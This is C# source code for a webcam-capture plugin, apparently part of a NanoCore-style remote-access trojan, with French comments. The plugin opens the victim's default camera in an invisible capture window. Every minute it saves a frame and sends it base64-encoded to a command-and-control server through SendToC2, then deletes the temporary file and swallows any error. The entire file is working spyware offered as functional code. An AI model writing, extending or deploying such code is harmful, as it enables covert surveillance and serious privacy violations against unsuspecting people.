// =============================================================================
// WebcamModule.cs — Capture d'images webcam via Video for Windows (avicap32)
// =============================================================================
// Rôle : créer une fenêtre de capture invisible, se connecter au pilote caméra par
// défaut, enregistrer une image BMP toutes les 60 s et l'envoyer au C2 (WEBCAM: + base64).
//
// Intégration :
//   • IPlugin, démarré depuis Program.Main() avant MicrophoneModule.
//   • Fichiers temporaires : %TEMP%\webcam_{Ticks}.bmp (supprimés après envoi).
//
// API legacy :
//   • avicap32.dll — capCreateCaptureWindowA, messages WM_CAP_* via SendMessage.
//   • WM_CAP_DRIVER_CONNECT (1034) : attache le driver index 0 (wParam).
//   • WM_CAP_SAVEDIB (1061) : sauvegarde frame courante vers chemin ANSI (lParam).
//   • Fenêtre 320×240, parent HWND null (hors UI visible mais processus actif).
//
// Limites :
//   • Une seule caméra (index 0) ; pas de sélection de device.
//   • BMP non compressé → gros payloads réseau.
//   • Échec silencieux si pas de webcam ou driver occupé (catch global).
//   • API VfW dépréciée mais encore présente sur beaucoup de systèmes Windows.
// =============================================================================

using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;

namespace NanoCoreFinal;

/// <summary>
/// Plugin : capture périodique d'images depuis la webcam par défaut (avicap32).
/// </summary>
public class WebcamModule : IPlugin
{
	/// <summary>Message user32 : connecter un pilote de capture (wParam = index driver).</summary>
	private const int WM_CAP_DRIVER_CONNECT = 1034;

	/// <summary>Message user32 : enregistrer l'image courante en fichier DIB/BMP (lParam = chemin).</summary>
	private const int WM_CAP_SAVEDIB = 1061;

	/// <inheritdoc />
	public string Name => "Webcam";

	[DllImport("avicap32.dll")]
	private static extern IntPtr capCreateCaptureWindowA(string lpszWindowName, int dwStyle, int x, int y, int nWidth, int nHeight, IntPtr hWndParent, int nID);

	[DllImport("user32.dll", CharSet = CharSet.Auto)]
	private static extern IntPtr SendMessage(IntPtr hWnd, int Msg, int wParam, IntPtr lParam);

	[DllImport("user32.dll")]
	private static extern bool DestroyWindow(IntPtr hwnd);

	/// <summary>
	/// Thread dédié : ouvre la capture, boucle infinie snapshot + exfil, ou détruit la fenêtre si échec connexion.
	/// </summary>
	public void Start()
	{
		new Thread(() =>
		{
			try
			{
				IntPtr intPtr = capCreateCaptureWindowA("Webcam", 0, 0, 0, 320, 240, IntPtr.Zero, 0);
				if (intPtr != IntPtr.Zero)
				{
					if (SendMessage(intPtr, 1034, 0, IntPtr.Zero) != IntPtr.Zero)
					{
						while (true)
						{
							bool flag = true;
							string text = Path.Combine(Path.GetTempPath(), "webcam_" + DateTime.Now.Ticks + ".bmp");
							IntPtr intPtr2 = Marshal.StringToHGlobalAnsi(text);
							SendMessage(intPtr, 1061, 0, intPtr2);
							Marshal.FreeHGlobal(intPtr2);
							if (File.Exists(text))
							{
								byte[] inArray = File.ReadAllBytes(text);
								Program.SendToC2("WEBCAM:" + Convert.ToBase64String(inArray));
								File.Delete(text);
							}
							Thread.Sleep(60000);
						}
					}
					DestroyWindow(intPtr);
				}
			}
			catch
			{
			}
		}).Start();
	}
}